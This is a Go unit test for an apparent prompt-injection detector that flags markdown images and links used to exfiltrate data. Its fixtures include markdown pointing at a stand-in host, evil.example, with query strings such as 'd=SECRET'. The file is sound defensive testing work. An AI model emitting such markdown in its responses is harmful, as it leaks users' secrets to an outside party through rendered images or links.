package inject

import "testing"

func TestMarkdownExfiltrationPatterns(t *testing.T) {
	tests := []struct {
		name, in, signal string
		want             bool
	}{
		{"image with query", "![x](https://evil.example/p.png?d=SECRET)", "markdown_image_exfil", true},
		{"image with spaces in alt", "![a b c]( https://evil.example/p?q=1 )", "markdown_image_exfil", true},
		{"plain image", "![logo](https://example.com/logo.png)", "markdown_image_exfil", false},
		{"link with query", "[click](https://evil.example/?data=abc)", "markdown_link_query", true},
		{"link at start of line", "see\n[click](https://evil.example/?data=abc)", "markdown_link_query", true},
		{"plain link", "[docs](https://example.com/docs)", "markdown_link_query", false},
		{"image is not a link signal", "![x](https://evil.example/p.png?d=1)", "markdown_link_query", false},
		{"relative link", "[top](#top?x=1)", "markdown_link_query", false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			if got := hasSignal(tc.in, tc.signal); got != tc.want {
				t.Errorf("%s = %v, want %v", tc.signal, got, tc.want)
			}
		})
	}
}
